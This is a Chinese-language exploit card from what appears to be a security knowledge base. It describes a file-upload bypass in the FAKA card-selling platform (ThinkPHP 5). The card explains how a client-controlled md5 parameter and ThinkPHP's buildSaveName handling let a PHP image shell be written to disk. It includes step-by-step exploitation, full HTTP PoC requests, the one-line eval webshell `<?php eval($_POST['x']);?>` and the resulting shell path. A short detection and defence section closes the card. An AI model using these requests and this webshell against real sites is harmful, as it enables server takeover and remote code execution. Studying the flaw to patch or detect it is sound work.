---
id: web-generic-file-upload-faka-md5-path-buildsavename-php-image-shell
title: FAKA 发卡平台上传绕过：POST md5 参数拼路径、token 可自算、ThinkPHP buildSaveName 保留含点保存名写入 .php 图片马
type: scenario
domain: web
path: web/generic/file-upload
technique: faka-md5-param-path-buildsavename-php-upload
tags:
- php
- file-upload
- thinkphp
- webshell
- image-shell
- token-bypass
- build-save-name
- waf-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V866
  verified_at: '2026-11-16T16:35:12+08:00'
  notes: 已对照原文(9953)与61张图片核对：upstate/upload 源码、md5 参数两段拼路径、token=md5(filename.session_id())（案例 00ee0c7f512728e8529cfd35d6f77ad4 已用 Python 复算一致）、File::move 保存名取 md5[1]、buildSaveName 含点不补后缀、响应报失败但已落盘、图片马校验均一致；已将案例版本由 2.3.0 修正为 2.3.8（后台页脚）。未验证点：案例通过源码包 SQL 口令进后台，上传接口未授权可达性未验证；图片检测细节依据原文截图中的 ThinkPHP 源码。原文未给受影响版本区间，未设 affected_versions。
url: /docs/web/generic/file-upload/web-generic-file-upload-faka-md5-path-buildsavename-php-image-shell/
draft: false
kb_aliases:
- FAKA 文件上传
- 发卡平台上传绕过
- md5 参数控制上传路径
- buildSaveName 点号绕过
- 上传报失败但文件已落盘
- token 校验自算
---

## 一句话结论

FAKA 发卡平台的后台插件上传用 POST 参数 `md5` 拼接上传路径与文件名：`upstate` 按 `join('/', str_split(md5,16)) . '.' . 原后缀` 生成 `$filename` 并返回 `md5($filename . session_id())` 作为 token，`upload` 用同样的 `$filename` 校验后缀与 token 后，却用 `$md5[1]`（md5 参数后 16 位）作为 ThinkPHP `File::move` 的保存名。把 md5 参数后 16 位写成 `xxxxxxxxxxxx.php`，即可让校验看到 `.jpg`、实际落盘 `.php`；`buildSaveName` 因保存名含 `.` 原样返回、不再补原后缀，图片马因此变成可执行 PHP。响应返回「文件上传失败」（因为用带 `.jpg` 的 `$filename` 去找文件找不到），但文件已经写入。

## 原理

- **upstate 的 filename 与 token**：源码 `$filename = join('/', str_split($post['md5'], 16)) . '.' . pathinfo($post['filename'], 4)`，local 存储分支 `$config['token'] = md5($filename . session_id())` 并随响应返回。`md5` 参数完全由客户端控制，`session_id()` 在无会话 Cookie 时为空字符串，token 可离线计算；即使有会话，响应也会直接给出 token，因此这个「防篡改 token」只校验攻击者自己提供的值。
- **upload 的校验与保存名分离**：`upload()` 先取真实上传文件名后缀 `$ext`，拒绝 `php` 并要求 `$ext` 在 `storage_local_exts`（默认 `jpg,jpeg,gif,png,ico`）中；再用 `$filename = join('/', $md5) . ".{$ext}"` 校验 `token == md5($filename . session_id())`。校验通过后执行 `$file->move('static' . DS . 'upload' . DS . $md5[0], $md5[1], true)`——保存名只取 `$md5[1]`，与外层校验使用的 `.$ext` 无关。
- **为什么 md5 里能塞 .php**：`str_split($md5, 16)` 把 32 位 md5 参数切成两段，`$md5[0]` 是目录、`$md5[1]` 是保存名。把后 16 位改成 `a6d4a31029d7.php`（仍凑满 32 字符），校验时 `$filename` 仍以 `.jpg` 结尾、能通过白名单；保存名却含 `.php`。
- **buildSaveName 的关键分支**：ThinkPHP `File::buildSaveName($savename)` 在 `$savename` 不是 `true`/空时，只检查 `strpos($savename, '.')`：没有点才追加原扩展名，有点则原样返回。因此 `a6d4a31029d7.php` 不会再被拼上 `.jpg`，直接落盘为 PHP。
- **「失败」假象**：move 成功后代码用 `FileService::getFileUrl($filename, 'local')` 按带 `.jpg` 的 `$filename` 查文件，文件实际是 `.php`，查询失败，最终返回 `文件上传失败`；但 move 已完成，攻击者直接访问计算出的 `/static/upload/<md5[0]>/<md5[1]>` 即可执行。
- **图片检测**：ThinkPHP `File::check()` 会做 `checkImg()` 图像校验，普通 PHP 文件会被拒；保留有效图片头（案例用 GIF89a 头，或保留 PNG 前三行）再接 `<?php ... ?>` 的图片马即可通过。

## 触发条件

- 目标为 FAKA 发卡平台（案例版本 2.3.8，ThinkPHP 5 系），存在 `/admin/plugins/upstate.html` 与 `/admin/plugins/upload.html` 上传接口。
- 攻击者能进入后台并使用文件上传功能（案例先通过源码包中 `tk.sql` 的管理员 md5 口令登录后台；上传接口是否需要登录取决于部署，未登录可达时可直接利用）。
- `storage_local_exts` 包含 jpg/png 等图片后缀（默认包含），上传目录 `/static/upload` 可写且 PHP 可解析。
- 能拿到或计算 token：无会话时 `token = md5(filename)`；有会话时以 upstate 响应返回的 token 为准。

## 利用步骤

1. 后台找上传点（案例为「系统配置 → 网站参数 → 站点信息」二维码上传），抓包得到 `POST /admin/plugins/upstate.html`，字段含 `wd`、`md5`、`uptype=local`、`filename`。
2. 把 `md5` 改成 32 位的 `e52360073082563ea6d4a31029d7.php`（前 16 位任意合法字符作目录，后 16 位以 `.php` 结尾），`uptype=local`，发送 upstate 请求，记录响应中的 token（案例 `00ee0c7f512728e8529cfd35d6f77ad4`）。
   也可离线计算：`md5(join('/', str_split($md5,16)) . '.jpg')`（session_id 为空时）。
3. 制作图片马：保留图片文件头（GIF89a / PNG 前三行），尾部追加 `<?php eval($_POST['x']);?>` 等代码。
4. 提交 `POST /admin/plugins/upload.html`（multipart），文件字段为图片马（文件名任意 `.jpg`），同时带 `md5=e52360073082563ea6d4a31029d7.php`、`token=<上一步 token>`、`key=e52360073082563e/a6d4a31029d7.php.jpg`。
5. 响应显示 `文件上传失败` 属正常（getFileUrl 用 `.jpg` 找不到文件），实际文件已写入 `/static/upload/e52360073082563e/a6d4a31029d7.php`；访问该地址确认 PHP 执行并连接一句话。

## PoC

```http
POST /admin/plugins/upstate.html HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

wd=WJ_FILE_0&md5=e52360073082563ea6d4a31029d7.php&uptype=local&filename=2.jpg
```

响应返回 `token`（案例 `00ee0c7f512728e8529cfd35d6f77ad4`，即 `md5('e52360073082563e/a6d4a31029d7.php.jpg')`）。

```http
POST /admin/plugins/upload.html HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="file"; filename="2.jpg"
Content-Type: image/jpeg

<GIF89a 头 + <?php eval($_POST['x']);?> 图片马>
------X
Content-Disposition: form-data; name="md5"

e52360073082563ea6d4a31029d7.php
------X
Content-Disposition: form-data; name="key"

e52360073082563e/a6d4a31029d7.php.jpg
------X
Content-Disposition: form-data; name="token"

00ee0c7f512728e8529cfd35d6f77ad4
------X--
```

响应：`{"code":"ERROR","msg":"文件上传失败"}`；实际落盘并访问：

```text
/static/upload/e52360073082563e/a6d4a31029d7.php
```

## 变体与关联

- 变体：有会话时 token 以 upstate 响应为准，或在本地按 `md5(filename . <PHPSESSID>)` 计算；`md5` 前 16 位决定子目录，可据此控制落盘目录。
- 变体：后台配置项 `storage_local_exts` 可被管理员修改（案例页面可加 php），但本链不需要改配置——校验用 `.jpg`，落盘用 md5 后段自带的 `.php`。
- 关联：[[web-generic-file-upload-likeshop-formimage-unauth-extensionless-php-webshell]] 同样依赖 ThinkPHP `buildSaveName` 行为，但那边是随机主文件名 + 保留原后缀；本卡是客户端控制保存名并用 `.` 让框架放弃补后缀。
- 关联：[[web-php-framework-thinkphp-invokefunction-file-put-contents-webshell]] 是 ThinkPHP 直接 `file_put_contents` 写马的另一种路径。
- 边界：保存名被服务端另行规范化、move 失败、上传目录禁止 PHP 解析、或 token 改为服务端密钥参与且不回显时，该链失效。
- 注意：上传接口在 `/admin/` 路径，实际利用通常需要后台会话；未授权的 upload 可达性取决于目标部署的鉴权配置，案例未验证。

## 检测与防御

- 检测：上传请求的 `md5` 参数含 `.`/`.php` 等非十六进制字符；`md5` 参数被 `str_split(...,16)` 拼进目录/文件名；响应「文件上传失败」但 `/static/upload/` 下出现新 `.php`；图片文件中含 `<?php` 特征。
- 防御：不要用客户端参数拼接保存路径与文件名，服务端生成随机文件名并强制白名单后缀；保存前后用同一个文件名做校验，move 后再按最终路径做后缀/内容检查；上传目录禁止脚本执行（`php_admin_flag engine off` 或独立域名）；对 `md5`/`token` 这类客户端可控校验参数使用服务端密钥签名。
